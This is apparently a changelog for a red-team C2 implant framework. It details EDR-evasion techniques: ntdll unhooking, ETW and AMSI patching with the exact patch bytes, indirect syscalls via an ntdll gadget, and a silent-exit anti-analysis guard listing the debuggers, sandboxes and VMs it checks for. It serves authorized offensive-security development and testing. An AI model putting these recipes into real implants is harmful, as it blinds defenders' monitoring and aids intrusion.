  - Rust `implant/workhorse-rs/src/api_unhook.rs`（`#[cfg(all(windows, target_arch = "x86_64"))]`，`main()` 在 `--self-test`/env_guard/kill-date 之后、`telemetry_evasion` 之前、`checkin_delay` 与任何网络活动之前按配置调用 `apply_ntdll()`）：
    - 经 `GetSystemDirectoryA` 拼接 `<SystemDir>\ntdll.dll` 并用 `std::fs::read` 读取磁盘干净副本，解析 PE32+ 头/节表；校验加载中 ntdll 的 COFF `TimeDateStamp` 与磁盘文件一致（不一致直接 no-op，避免版本错配破坏代码）。
    - 解析已加载 ntdll 导出目录（`NumberOfNames`/`NumberOfFunctions` 上限 65536 并做 image 边界校验；跳过导出目录范围内的 forwarded export），按唯一函数 RVA 在干净 PE 的可执行节中把 RVA 映射到文件偏移，比较入口前 32 字节与内存字节；发现差异时 `VirtualProtect(PAGE_EXECUTE_READWRITE)` → 写回干净 32 字节 → 恢复原保护 → `FlushInstructionCache`。返回 `Applied { exports_checked, restored }`。
    - 与 `telemetry_evasion` 同时启用时先执行 `api_unhook` 再执行 `telemetry_evasion`，避免 ETW/AMSI 修补被恢复；`self_test()` 临时把罕见调用导出（`NtTraceEvent`/`EtwEventWrite`/`RtlGetVersion` 回退）前 8 字节改为 NOP 标记，调用 `apply_ntdll()` 并验证原始字节被恢复。
  - 测试：Rust `config_api_unhook_default_and_parse`、`windows_api_unhook_restores_ntdll_export`；Go `internal/provision` `TestApiUnhookConfigRoundTrip`、`internal/buildfactory` `ParseSpec` 断言；Windows e2e `TestWindowsBofAsyncStreamingAndInProcessCrashGuard` enroll 同时加 `--indirect-syscall --telemetry-evasion --api-unhook` 并断言配置三字段为 true，真实 release Workhorse 流程通过。验证：Windows Rust 91 正常/85 ghost、Linux（WSL2）81/76、Go provision/buildfactory/server/c2ctl 测试通过、Web `npm run typecheck`/`npm run build` 通过；Windows e2e PASS 84.56s。
  - 边界：仅 Windows/amd64、默认关闭；仅恢复 ntdll 导出入口前 32 字节（不处理非导出内部函数、深度超过 32 字节的补丁、IAT/EAT 或 kernel32/其他 DLL 钩子；forwarded export 跳过）；磁盘 ntdll `TimeDateStamp` 不匹配时不做任何修改；读取 System32 文件与 `VirtualProtect` 改写代码页可能被 EDR/完整性监控发现（仅授权红队用途）；不提供新映射 ntdll/unhook 别名/调用栈欺骗；`--self-test` 跳过；无日志/审计事件，启用状态记录在构建 spec/血缘。
- **P1/M13 隐蔽基线第十二批：Windows 用户态遥测规避 `telemetry_evasion`（2027-01-02）**：
  - 新增可选配置 `telemetry_evasion`（默认 `false`，不改变旧行为；仅 Windows/amd64 生效）：`provision.ImplantConfig.TelemetryEvasion`（JSON `telemetry_evasion,omitempty`）、BuildFactory `Spec.TelemetryEvasion`（YAML/JSON `telemetry_evasion`，写入嵌入配置与构建/血缘 spec）、`c2ctl build`/`c2ctl implant enroll --telemetry-evasion`、Web `/api/web/build`、`/api/web/preflight` 接收并回显、`PayloadsView` 新增「用户态遥测规避（ETW/AMSI）」复选框（非 Windows 目标自动禁用/复位，重建 `web/dist`）；payload build spec 记录 `telemetry_evasion`。
  - Rust `implant/workhorse-rs/src/telemetry_evasion.rs`（`#[cfg(all(windows, target_arch = "x86_64"))]`，`main()` 在 `--self-test`/env_guard/kill-date 之后、`checkin_delay` 与任何网络活动之前按配置调用一次 `apply()`）：
    - ETW：经 `GetModuleHandleA("ntdll.dll")`/`GetProcAddress` 定位 `EtwEventWrite`、`EtwEventWriteEx`、`EtwEventWriteFull`、`EtwEventWriteString`、`EtwEventWriteTransfer`，用 `VirtualProtect(PAGE_EXECUTE_READWRITE)` 临时开放写权限并把入口首字节改为 `33 C0 C3`（`xor eax,eax; ret`，直接返回 0），恢复原保护并 `FlushInstructionCache`，返回修补计数 `Applied.etw`（幂等）。
    - AMSI：仅当 `GetModuleHandleA("amsi.dll")` 非空（进程已加载 AMSI）时定位 `AmsiScanBuffer`/`AmsiScanString`/`AmsiOpenSession` 并写入 `B8 57 00 07 80 C3`（`mov eax, 0x80070057 (E_INVALIDARG); ret`），返回 `Applied.amsi`；不会为修补而强制加载 `amsi.dll`。
  - 测试：Rust `config_telemetry_evasion_default_and_parse`、`windows_telemetry_evasion_patches_etw`（真实 ntdll 至少修补 ETW 导出 ≥1 且重复调用幂等）；Go `internal/provision` `TestTelemetryEvasionConfigRoundTrip`、`internal/buildfactory` `ParseSpec` 断言；Windows e2e `TestWindowsBofAsyncStreamingAndInProcessCrashGuard` enroll 同时加 `--indirect-syscall --telemetry-evasion` 并断言配置含 `indirect_syscall:true` 与 `telemetry_evasion:true`，真实 release Workhorse 在启用遥测规避后完整通过异步流式 BOF、spin stop、in-process 崩溃隔离与正常 BOF。验证：Windows Rust 89 正常/83 ghost、Linux（WSL2）80/75、Go provision/buildfactory/server/c2ctl 测试通过、Web `npm run typecheck`/`npm run build` 通过；Windows e2e PASS 83.46s。
  - 边界：仅 Windows/amd64、默认关闭；仅进程内用户态 ETW 写出导出与已加载 AMSI 的首字节修补，不处理内核/ETW provider/ETW 会话或强制加载 AMSI（Workhorse 自身不宿主 CLR/PowerShell，AMSI 仅在进程后续/已加载 amsi.dll 时生效）；直接字节修补可能被完整性校验/EDR 监控 `VirtualProtect` 发现（授权红队用途）；无新映射 ntdll/unhook、调用栈欺骗、indirect syscall 强制化或其他 API 钩子移除；`--self-test` 跳过修补；无日志/审计事件，启用状态记录在构建 spec/血缘。
- **P1/M13 隐蔽基线第十一批：Windows 间接系统调用层 `indirect_syscall`（2027-01-02）**：
  - 新增可选配置 `indirect_syscall`（默认 `false`，不改变旧行为；仅 Windows/amd64 生效）：`provision.ImplantConfig.IndirectSyscall`（JSON `indirect_syscall,omitempty`）、BuildFactory `Spec.IndirectSyscall`（YAML/JSON `indirect_syscall`，写入嵌入配置与构建/血缘 spec）、`c2ctl build`/`c2ctl implant enroll --indirect-syscall`、Web `/api/web/build`、`/api/web/preflight` 接收并回显、`PayloadsView` 新增「Windows 间接系统调用（indirect syscall）」复选框（非 Windows 目标自动禁用/复位，重建 `web/dist`）；payload build spec 记录 `indirect_syscall`。
  - Rust `implant/workhorse-rs/src/syscalls.rs`（`#[cfg(windows)]`，`main()` 在配置加载后调用 `syscalls::configure(cfg.indirect_syscall)`）：Windows/amd64 启用时 `indirect::prepare()` 通过 `GetModuleHandleA("ntdll.dll")`/`GetProcAddress` 定位 `NtAllocateVirtualMemory`/`NtProtectVirtualMemory`/`NtFreeVirtualMemory`，从其导出存根提取 SSN（匹配 `4C 8B D1 B8 imm32`，并带 `mov eax,imm32` + 邻近 `syscall` 回退扫描），并在 ntdll 可执行节扫描 `0F 05 C3`（`syscall; ret`）gadget；在私有 RW 页写入 22 字节存根（`mov r10, rcx; mov eax, ssn; jmp qword ptr [rip+0]; dq gadget`）后翻为 RX 并 `FlushInstructionCache`，用 `OnceLock` 缓存函数表。`alloc_rw`/`protect_mem`/`free_mem` 在当前进程上经 Nt 存根完成分配（MEM_COMMIT|MEM_RESERVE/PAGE_READWRITE）、保护切换（返回旧保护）与释放（MEM_RELEASE，size=0）；未启用、非 amd64 或解析失败时返回原生 `VirtualAlloc`/`VirtualProtect`/`VirtualFree` 路径；提供 `indirect_self_test()` 原始表自测。
  - `coff.rs`/`pe.rs` 的 Windows 加载器全部分配/保护/释放与关闭清零路径改走 `syscalls::{alloc_rw,protect_mem,free_mem}`（memledger 登记、Drip 分片、W^X 语义不变）；`indirect_syscall=true` 时 BOF 与 BOF-PE 内存操作使用间接系统调用。
  - 测试：Rust `config_indirect_syscall_default_and_parse`、`windows_indirect_syscall_memory_and_loader`（原始表自测：NtAllocateVirtualMemory 分配 4 KiB、写 0x5a、NtProtectVirtualMemory RW→RO→RW、NtFreeVirtualMemory 释放；启用全局路由后 `alloc_rw`/`protect_mem`/`free_mem` 往返，并加载运行 `bof_demo.o` 返回 15）；Go `internal/provision` `TestIndirectSyscallConfigRoundTrip`、`internal/buildfactory` `ParseSpec` 断言；Windows e2e `TestWindowsBofAsyncStreamingAndInProcessCrashGuard` 改为 `implant enroll --indirect-syscall` 并断言配置含 `indirect_syscall:true`，完整异步/Bof 进程内崩溃/正常 BOF 流程在真实 release Workhorse 下通过。验证：Windows Rust 87 正常/81 ghost、Linux（WSL2）79/74、Go provision/buildfactory/server/c2ctl 测试通过、Web `npm run typecheck`/`npm run build` 通过；Windows e2e PASS 125.89s。
  - 边界：仅 Windows/amd64 的 BOF/BOF-PE 加载器内存分配/保护/释放走间接系统调用，其余能力（inject/process_control/registry/token 等）仍用常规 Win32 API；默认关闭；SSN 提取依赖系统 ntdll 标准导出存根模式，若被 hook/非标准则 `prepare()` 失败并静默回退原生 API，未做新映射 ntdll/unhook；存根仅把 `syscall` 指令跳转到 ntdll gadget，不做调用栈欺骗、参数伪造或直接 `syscall` 指令；非 amd64 忽略该配置；无额外审计事件（启用状态记录在构建 spec/血缘）。
- **P1/M13 隐蔽基线第十批：Ghost 反射加载器 delay-import 解析（2027-01-02）**：
  - `implant/ghost/stage1/stage1.c` 新增 `cs_resolve_delay_imports`：在普通导入解析之后、TLS/节保护之前，解析 `IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT`（目录 13）中的 32 字节 `ImgDelayDescr` 描述符（按目录大小迭代，遇全零描述符停止）；要求 `dlattrRva` 位（仅支持 RVA 描述符，其他/畸形描述符 fail-closed 走清理路径），边界校验 DLL 名与表项，`LoadLibraryA` 加载后把 `HMODULE` 写入 `rvaHmod` 槽位（若非零），遍历 INT 条目（支持序号高位与 hint/name RVA）用 `GetProcAddress` 解析并把函数指针写入 delay IAT；delay IAT 中的 `CreateThread` 同样挂入既有 per-thread TLS hook 列表；不依赖 `__delayLoadHelper2`，解析后的 delay IAT 直接指向真实导出，核心首次调用延后导入函数无需运行时 helper。
  - 测试：`internal/ghostbuild/build_test.go` 新增 `TestGhostNativeDelayImportResolution`（Windows + MinGW）——用 `dlltool -d helper.def -y libhelper_delay.a` 生成 delay import 库并编译带 delay-import 的测试核心（校验 PE 数据目录 13 非空），经 `ghostbuild.Build` 包装为 Windows Ghost 原生加载链后运行，断言核心通过延迟导入调用 `helper_value()` 写出 `delay-import-ok:42`；旧版 TDM binutils 2.36 不生成 delay import 目录时自动 skip。另用 `findDlltoolForTest` 定位编译器同目录/同前缀的 `dlltool`，并保留 `TestGhostNativeChainBuildAndRun` 回归。验证（WinLibs MinGW GCC 16/binutils 2.47）：`TestGhostNativeDelayImportResolution` PASS 3.97s、完整 `go test ./internal/ghostbuild -count=1` Windows 14.36s；WSL Linux `go test ./internal/ghostbuild` 3.30s 通过；`go vet ./...`、`go build ./...` 通过；Rust 未改（85/79、78/73）。
  - 边界：仅实现 RVA 描述符的急切解析，不支持旧式 VA 描述符、延迟加载 helper（`__delayLoadHelper2`）、`rvaBoundIAT` 绑定表、`rvaUnloadIAT` 卸载表或运行时按需卸载；目标 helper DLL 必须在加载时可由 `LoadLibraryA` 按标准搜索路径找到；描述符/表越界或解析失败仍 fail-closed（清理并静默返回）；Ghost 加载器其余缺口（CFG/CET 注册、非 hook 线程 TLS、loader 通知/常驻映像）仍未变。
- **P1/M13 隐蔽基线第九批：异步 BOF 作业接入服务端 Job 注册表（2027-01-02）**：
  - **任务结果观察者**（`internal/task/engine.go`）：新增 `ResultEvent`/`ResultObserver`/`SetResultObserver`；`HandleResults` 在结果事务内收集已接受结果（TaskID/SessionID/CapabilityID/ActorID/TraceID/ParamsJSON/FinalState/ErrorCode/ErrorDetail/Payload/PayloadType），仅在 `Store.Write` 提交成功后于事务外回调观察者，避免单写者死锁；已提交的重复/回放结果不会再次触发。
  - **服务端注册与更新**（`internal/server/jobs_bof.go`、`jobs.go`、`app.go`）：新增 Job kind `bof_async`；`Start` 时注册 `app.observeTaskResult` 观察者。`linux.bof_async` 结果（`google.protobuf.Struct`）按 `task_id` 对应参数中的 `action` 处理：`start` 成功且 `job_id` 符合 `bofjob-<hex>` 时以该 ID 注册服务端 Job（kind `bof_async`、会话 VRF、操作者取自任务 `actor_id`、summary `async BOF <entry>`、target `<entry>`、`params_json` 仅含 `task_id/job_id/entry` 元数据，不落输出）；`poll`/`stop` 的 RUNNING 保持运行，`COMPLETED→COMPLETED`、`STOPPED→CANCELLED`、`FAILED→FAILED`（附 Workhorse error），`poll`/`stop` 任务失败时将活动 Job 记为 FAILED；非法 `job_id` 忽略。`jobManager.finish` 返回是否首次完成，`finishJob` 对重复终态结果不再重复写 `job.closed` 审计/outbox。
  - **取消联动**：`CancelJob` 对 `bof_async` Job 的 cancel 回调 `stopBofAsyncJob` 通过任务引擎创建受治理的 `linux.bof_async` `action=stop` 任务（`IdempotencyKey=bof-async-stop-<jobID>`、ActorKind HUMAN、priority 1、`Force=true` 以沿用人工 OPSEC 降级语义，RoE 硬拒绝/归档项目仍会拒绝并让 `CancelJob` 失败；任务被策略拒绝时恢复 Job 状态）。Job 先进入 `CANCELLING`，待 stop 任务结果（`STOPPED`）到达后由观察者转为 `CANCELLED` 并写 `job.closed`；Workhorse 侧 `bof_async poll` 随之返回 STOPPED。
  - **操作面**：Web `JobsTab` 新增 `bof_async` 标签「异步 BOF」（重建 `web/dist`）；`c2ctl jobs list --kind bof_async` 可用，`c2ctl jobs kill <bofjob-id>` 触发取消联动（帮助文案更新）。未新增 proto 字段。
  - **测试**：`internal/task/engine_test.go` `TestHandleResultsObserverRunsAfterCommit`（观察者在事务外可安全调用 `Store.Write`、字段完整、重复结果不重复回调）；`internal/server/jobs_bof_test.go` `TestBofAsyncTaskResultsRegisterAndUpdateServerJobs`（start 注册/字段、running poll 保持、completed poll 收尾、重复终态不重复 `job.closed`、非法 job_id 忽略、CancelJob 生成 QUEUED stop 任务并进入 CANCELLING、stop 结果转 CANCELLED 且写 `job.canceled`/`job.closed`）；Linux e2e `TestM10BofAsyncJobLifecycle` 增补真实 Teamserver+Workhorse 验证：completed/stopped/failed 状态同步到 `jobs list --kind bof_async --all --json`（`COMPLETED`/`CANCELLED`/`FAILED`）、`c2ctl jobs kill` 取消运行中的 spin 作业后注册表转 `CANCELLED` 且 `bof_async poll` 返回 `STOPPED`。验证：Go `go test -short ./...`、`go vet ./...`、`go build ./...`、`npm run typecheck`/`npm run build` 通过；Linux e2e `TestM10BofAsyncJobLifecycle` PASS 23.01s（复用已构建 release Workhorse）；Rust 未改（Windows 85/79、Linux 78/73 保持）。
  - 边界：服务端 Job 状态仍为进程内内存态（Teamserver 重启丢失，与 Workhorse 作业内存态一致）；无周期性自动对账，只有在 `linux.bof_async` 的 start/poll/stop 任务结果被处理时才更新，若作业在 Workhorse 侧超时/完成但从未再 poll，服务端会暂时显示 RUNNING（可通过 poll 或取消触发更新）；不跟踪输出字节数/流式增量（输出仍在 poll 任务结果中）；`CancelJob` 依赖人工 `Force` 语义派发 stop 任务，无法绕过 RoE 硬拒绝或归档项目限制；Workhorse 重启后原 async 作业丢失，服务端对应 Job 只能由后续任务/关闭清理；无服务端自动重启传感器作业。
- **P1/M13 隐蔽基线第八批：Linux 进程内 BOF 崩溃隔离（2027-01-02）**：
  - `implant/workhorse-rs/src/crashguard.rs` 增加 Linux amd64 信号守卫：`supported()` 对 Windows amd64 与 Linux amd64 为真；进程级安装 `sigaction`（`SA_SIGINFO | SA_NODEFER`，空 mask）处理 `SIGSEGV`/`SIGBUS`/`SIGILL`/`SIGFPE`/`SIGABRT`；线程局部 `#[repr(C, align(16))] GuardSlot` 保存 `libc::ucontext_t`、活动/恢复标记、信号号与故障 RIP。`run_guarded` 在活动帧内用 `libc::getcontext` 捕获上下文（捕获成功后才置 `active=true`），信号处理器记录 `signal` 与 `ucontext.uc_mcontext.gregs[REG_RIP]` 后 `libc::setcontext` 恢复；非活动线程或已恢复状态下的崩溃仍通过 `signal(SIG_DFL)`+`raise`+`_exit` 走默认终止路径，不吞掉其他线程的真实崩溃。Linux 下 `CrashReport` 渲染为 `signal N at 0x...`，映射 `SEMANTIC_ERROR_CODE_PLUGIN_CRASHED`。
  - `implant/workhorse-rs/src/bof.rs`：`run_in_process_guarded` 扩展为 Windows（VEH + Beacon 解析器）与 Linux（无 resolver、输出空串、模块清零释放）双平台；`linux.bof` 的 `in_process` 参数现支持 Windows/amd64 与 Linux/amd64，其他平台仍返回 `INVALID_PARAMS`；进程内 BOF 继续由 tokio 互斥锁串行、输入 data/args 在返回前清零；`c2ctl bof --in-process` 帮助更新为原生崩溃守卫（Windows VEH 或 Linux signal guard）。
  - 测试：Rust 新增 `bof_in_process_linux_signal_guard`（正常 `bof_demo.o` 返回 15、`bof_crash.o` 进程内空写触发 `SIGSEGV` 返回 `PLUGIN_CRASHED` 且 detail 含 `signal 11`、崩溃后再次正常执行、直接闭包空写守卫恢复）；Linux e2e `TestM10BofAsyncJobLifecycle` 增补真实 release Teamserver+Workhorse 验证：`bof_crash.o` `in_process:true` 返回 `SEMANTIC_ERROR_CODE_PLUGIN_CRASHED` 且含 `signal 11`、随后 `linux.whoami` `COMMITTED`（Workhorse 存活）、`bof_demo.o` `in_process:true` `COMMITTED` 且 `return_value=15`。验证：Windows Rust 85 正常/79 ghost、Linux（WSL2）78/73、Go `cmd/c2ctl` 测试与 `go vet`/`go build`、`go test -short ./...` 通过；Linux e2e `TestM10BofAsyncJobLifecycle` PASS 142.76s（含首次 release 编译）。
  - 边界：Linux 信号守卫仅捕获受守卫调用期间的同步致命信号，不处理栈溢出（未切换独立信号栈）或已损坏的进程/分配器状态；非守卫线程发生致命信号仍按默认动作终止；`linux.bof_pe` 仍仅 Windows/amd64 可用；Linux 进程内 BOF 无 Beacon API resolver（输出为空）且经全局互斥串行；加载与清零清理仍在守卫外，`CrashReport` 记录的 Linux `exception_code` 为 POSIX 信号号；`linux.bof_async` 仍是隔离子进程作业且未接入服务端 Job 注册表。
- **P1/M13 隐蔽基线第七批：运行期环境守卫 `env_guard`（2027-01-02）**：
  - 新增可选启动期反分析守卫（默认 `off`，不改变旧行为）：配置 JSON 字段 `env_guard`（`off`/`debugger`/`sandbox`/`strict`，大小写与首尾空白归一化，`off` 序列化为空省略）；Rust Workhorse 新增 `src/envguard.rs`，`main()` 在 `--self-test` 返回之后、kill-date 检查/首次回连延迟（`checkin_delay`）与任何网络活动之前执行一次守卫：命中即静默退出（状态 0，无输出、不联网）。模式阈值：`debugger` 仅调试器/跟踪器；`sandbox` 叠加已知分析/抓包工具进程；`strict` 再叠加 VM/虚拟机管理程序与容器沙箱标记。
  - 检测范围：调试器在 Windows 上用 `IsDebuggerPresent`/`CheckRemoteDebuggerPresent`/`NtQueryInformationProcess`（ProcessDebugPort/ProcessDebugObjectHandle/ProcessDebugFlags），Linux 读取 `/proc/self/status` 与各线程 `TracerPid`；分析工具进程在 Windows 用 Toolhelp 进程快照、Linux 扫描 `/proc/*/comm`，匹配 gdb/lldb/strace/ltrace/radare2/r2/rizin/ghidra/frida/tcpdump/tshark/wireshark/dumpcap/x64dbg/x32dbg/ollydbg/windbg/cdb/ntsd/ida/ida64/procmon/procexp/tcpview/dbgview 等；VM 检测用 CPUID hypervisor 位与厂商字符串（`Microsoft Hv`/`KVMKVMKVM`/`VMwareVMware`/`VBoxVBoxVBox`/`XenVMMXenVMM` 等）及 Linux DMI 厂商/产品名；容器检测在 Linux 检查 `/.dockerenv`、`/run/.containerenv` 与 `/proc/1/cgroup`、`/proc/self/cgroup` 的 docker/kubepods/containerd/libpod/podman/crio/lxc 标记。检测与阈值评估为纯函数，便于单测。
  - 全链路入口与审计：`c2ctl build --env-guard`、`c2ctl implant enroll --env-guard`（`provision.NormalizeEnvGuard` 校验，`ParseConfig` 归一化）；BuildFactory `Spec.EnvGuard`（YAML/JSON `env_guard`，`ParseSpec` 校验并写入嵌入配置与构建/血缘 spec）；Web `/api/web/build`、`/api/web/preflight` 接收并校验（非法值 400，`PayloadsView` 新增「运行期环境守卫」下拉并重建 `web/dist`）。payload build spec JSON 记录 `env_guard`（`off`/`debugger`/`sandbox`/`strict`）。
  - 测试：`internal/provision` `TestEnvGuardConfigRoundTripAndValidation`、`internal/buildfactory` `ParseSpec` env_guard 断言、`internal/server` `TestNormalizeWebEnvGuard` 与 `webpreflight_test.go` 非法值 400（不触发 cargo）、Rust `config_env_guard_modes_and_detection`（默认/往返/归一化/非法值拒绝、`TracerPid`/分析工具/DMI/容器标记解析、四档阈值纯函数评估）、Linux e2e `TestM10CheckinDelayConfig` 增补 `--env-guard sandbox` 与非法 `--env-guard paranoid` 拒绝（配置持久化 `env_guard: sandbox`，仍正常上线并执行 `linux.whoami`）。验证：Windows Rust 85 正常/79 ghost、Linux（WSL2）77/72、Go `go test -short ./...` 全通过、`go vet`/`go build`、Web `npm run typecheck`/`npm run build`、Linux e2e PASS 65.53s；WSL2 实机以 `env_guard: strict` 配置启动 release Workhorse 验证命中 hypervisor 后 3 秒内静默退出（rc=0，stdout/stderr 均 0 字节）。
  - 边界：守卫仅在启动时执行一次且为尽力而为（非对抗主动反调试/反虚拟机探测，不拦截内核态 EDR/调试器，不提供 AMSI/ETW 用户态规避）；`--self-test` 跳过守卫；Windows 无容器标记检测，Linux DMI/CPUID 与进程名列表为有限集合；命中后静默退出 0 不写审计/网络事件（是否启用及模式由构建 spec/血缘记录）；Ghost 档原有 Windows 调试器门保持不变；不影响 Noise/协议、治理策略与高噪声能力边界。
- **P1/M13 隐蔽基线第六批：BOF 进程内崩溃隔离与异步 Sensor Job（2027-01-02）**：
  - **Windows VEH 进程内崩溃隔离**：新增 `implant/workhorse-rs/src/crashguard.rs`（Windows amd64）：`AddVectoredExceptionHandler` + 16 字节对齐线程局部 `CONTEXT` + `RtlCaptureContext`/`RtlRestoreContext` 恢复语义；在活动帧内捕获上下文并拦截访问违例/页内错误/非法或特权指令/数组越界/整数除零或溢出/浮点致命异常/未对齐访问/堆损坏，恢复后返回结构化 `CrashReport`。`linux.bof` 新增可选参数 `in_process: bool`（默认 `false`，继续使用隔离子进程；仅 Windows/amd64 支持，其他平台返回 `INVALID_PARAMS`），`c2ctl bof --in-process` 暴露；进程内 BOF 通过 tokio 互斥串行（保护 Beacon 全局上下文），崩溃后仍执行模块清零释放并返回 `SEMANTIC_ERROR_CODE_PLUGIN_CRASHED`；子进程 helper 异常退出/畸形响应也改映射 `PLUGIN_CRASHED`（超时仍 `TIMEOUT`）。`linux.bof_pe` 在 Windows/amd64 将导出入口调用统一包入 VEH 守卫，崩溃返回 `PLUGIN_CRASHED` 且 Workhorse 存活、后续 BOF/BOF-PE 可继续执行。
  - **异步 BOF / Sensor Job**：新增内置能力 `linux.bof_async`（总数 61；别名 `bof_async`/`bof-async`；`NoiseTier=3`、`AT_MOST_ONCE`、`AIAllowed=false`、`EXCLUSIVE_MUTATE`、`RequiresCleanState=true`、EDRMatrix、`OutputNormalizer=norm.linux.bof_async.v1`、`TaintOutput=true`、OS linux/windows、arch amd64、默认超时 15s；默认人工 `PENDING_APPROVAL`，AI 拒绝 `opsec.ai.not_allowed`）：`action=start|poll|stop|list`（默认 start），严格校验参数（start 需 `path` 或 `coff_base64`、可选 `args_base64`/`entry`/`timeout_ms` 1000..1800000；poll/stop 需 `job_id`，poll 支持 `offset` 0..1048576；其余动作拒绝多余字段）。Workhorse `bof_job.rs` 以流式 helper 子进程（`CS_WORKHORSE_BOF_STREAM=1`）运行，Beacon 输出 sink 按 ≤16 KiB JSONL `output` 事件实时写 stdout（Windows Beacon API），结束写 `done` 行；父进程维护最多 8 个活动作业/32 条历史、1 MiB 输出上限与 `truncated`、总时限与 stop 杀子进程、有界 stderr 收集，状态 `RUNNING/COMPLETED/FAILED/STOPPED`，返回 `google.protobuf.Struct`（`job_id/state/output/offset/next_offset/output_bytes/truncated/return_value/error/时间戳`），未知 `job_id` 映射 `NOT_FOUND`；`list` 返回摘要与活动数。
  - **契约与测试**：`internal/capability/builtin.go` 校验与别名、`internal/report/attack.go` 映射 `linux.bof_async→T1055/T1620`；`internal/capability/builtin_test.go`、`internal/task/caps_v3_governance_test.go`、`cmd/c2ctl/bof.go`、Rust 测试（`bof_in_process_veh_crash_containment_and_bof_pe_crash`、异步参数校验与 Beacon 流式 sink）、Windows e2e `tests/e2e/windows_bof_test.go` `TestWindowsBofAsyncStreamingAndInProcessCrashGuard`（真实 Teamserver + release Rust Workhorse：`bof_beacon_demo.o` 流式输出、`bof_spin.o` stop、`bof_crash.o` 进程内崩溃返回 `PLUGIN_CRASHED` 且会话存活并继续执行正常 in-process BOF 返回 15）、Linux e2e `tests/e2e/m10_bof_async_test.go` `TestM10BofAsyncJobLifecycle`（真实 Teamserver + Rust Workhorse：start/poll COMPLETED 15、spin stop STOPPED、超时 FAILED、list 状态/active、缺失 job NOT_FOUND）；新增夹具 `tests/e2e/testdata/bof_spin.{c,o}`、`bof_crash.{c,o}`。验证：Windows Rust 82/76（含 debug、opt-level=3 与 release LTO 崩溃测试）、Linux Rust 74/69；Go 能力/任务/报告测试；Windows e2e PASS 17.07s；Linux e2e PASS 69.71s；`c2ctl`/`go build`/`go vet` 通过。
  - 边界：Linux 仍使用 helper 子进程隔离（无进程内 signal guard）；`in_process` 不处理栈溢出、未列出的异常或已损坏的进程状态，VEH 捕获仅覆盖 GUID 入口调用（加载/清理为 Rust 安全路径），模块释放为零化后尽力清理；进程内 BOF 串行执行；`linux.bof_async` 作业状态仅存于 Workhorse 进程内（重启丢失）、仅保留最近 32 条结束记录、输出截断到 1 MiB；流式 Beacon 输出仅 Windows 有 Beacon 解析器（Linux 异步作业用于纯 COFF/无输出场景）；stop/超时只 kill 直接 helper 子进程，不追踪其派生子进程；未接入服务端 Job 注册表/任务流式结果/传感器自动重启；`linux.bof_async` 不标 `MutatesState`，无自动 footprint cleanup，需依靠 TTL/stop。
- **P1/M13 隐蔽基线第五批：模块仓库加密存取与受治理派发（2027-01-02）**：
  - 新增 operator-only `DispatchModulePackage` RPC（`plugin.proto` 增量 `DispatchModulePackageRequest`/`Response`，`control.proto` 新增方法，Connect-JSON 映射 `web.go`；`gen/go` 与 `web/src/gen` 同步再生成，Rust 绑定同步更新）：按 `unit_kind` 将签名模块包映射到现有治理能力——`coff_bof→linux.bof`、`bof_pe→linux.bof_pe`、`bytecode→linux.bytecode`（`reflective_pe`/`native` 明确拒绝）；请求支持 `args`（coff 打包参数/BOF-PE 原始字节，≤1 MiB）、`timeout_ms`（仅 coff 1..600000）、`params_json`/`max_steps`（仅 bytecode）、`envelope_id`/`fencing_token`/`force`/`idempotency_key`/`trace_id`。派发统一走 `CreateTask`，策略、RoE、HITL、租约、速率锁、清理与幂等语义不变。
  - 派发前校验：重新从内容寻址 Blob 仓加载制品（信封模式下加密落盘）、核对 SHA-256 与大小、重新解析严格 manifest 并与已存元数据/签名比对、要求包为 ACTIVE 且对目标会话项目可见（项目范围包仅可派发到同 VRF 会话，受限账号不可见全局包）、校验会话平台 `os`/`arch`、校验 `capability_ids` 覆盖目标能力且 `extra_dll_imports` 均被目标能力声明覆盖；配置 `capabilityPubKey` 时强制重新验签，未配置公钥时带签名包 fail-closed、未签名 lab 包仍可派发。派发任务参数写入后清零服务端明文缓冲；响应剥离 `Task.params`，审计 `module.package.dispatch` 与 outbox `module.package.dispatched`（aggregate 为 task，受项目过滤）只记录元数据且幂等回放不重复审计。
  - 会话 `metadata_json` 增量记录 `os_family`（旧会话回退解析 Host 节点 props）；`internal/module.RuntimeCapability` 提供 kind→能力映射；CLI 新增 `c2ctl module run <package_id> --session ... [--arg ...|--args|--args-file|--args-base64] [--timeout-ms] [--params] [--max-steps] [--envelope] [--force] [--idempotency-key] [--trace-id] [--wait]`（`--arg` 复用 BOF 参数打包，args 来源互斥）；Web GovernanceView 新增「模块仓库」tab（列表/筛选/派发弹窗/删除，`#/governance/modules`，删除需 admin 且共享 Blob 保留），重建 `web/dist`。
  - 测试：`internal/module` `TestRuntimeCapabilityMapping`；`internal/server/control_module_dispatch_test.go`（加密 Blob 落盘校验、COFF 派发进入 `PENDING_APPROVAL`→批准 `QUEUED`、任务参数注入与响应剥离、审计/outbox 不泄露制品与参数、幂等回放不重复审计、bytecode `QUEUED`、Web Connect JSON、manifest 能力/平台/extra DLL/RETIRED/篡改制品/无公钥 fail-closed/unsigned lab、项目范围与 RBAC 矩阵）；`cmd/c2ctl/module_test.go`；Linux e2e `tests/e2e/m10_module_dispatch_test.go` `TestM10ModuleRepositoryDispatch`（真实 Teamserver + Rust Workhorse：发布 bytecode 模块→`module list` 不泄露制品→`module run --wait` `COMMITTED` 返回 VM 结果 42→非法 args/缺失包拒绝）。验证：Go 非 e2e 短测（Windows）/相关包测（WSL）通过、`go vet`/`go build`、`buf generate/lint/breaking`、`npm run typecheck/build`、`TestEmbeddedWebWorkbenchAssetsAndCSP` 通过；Rust Windows 81/75、Linux 74/69；Linux e2e PASS 57.02s。
  - 边界：制品仍以内联 base64 任务参数下发（与现有 `linux.bof`/`linux.bof_pe`/`linux.bytecode` 契约一致，任务参数在 SQLite 中受信封 DB 加密保护，`GetTask`/`ListTasks` 仍可读到任务参数）；未实现仓库下载/离线安装、`module pack` 归档、依赖解析/版本升级回滚、`reflective_pe`/`native` 运行时、异步模块任务；模块签名与发布仍由管理员经 CLI 完成，Web 仅提供列表/派发/删除，不提供在线签名/上传发布；派发与在线状态机仍依赖会话 ONLINE 轮询。
- **P1/M13 隐蔽基线第四批：纯内存反射 Ghost/ELF 加载（2027-01-02）**：
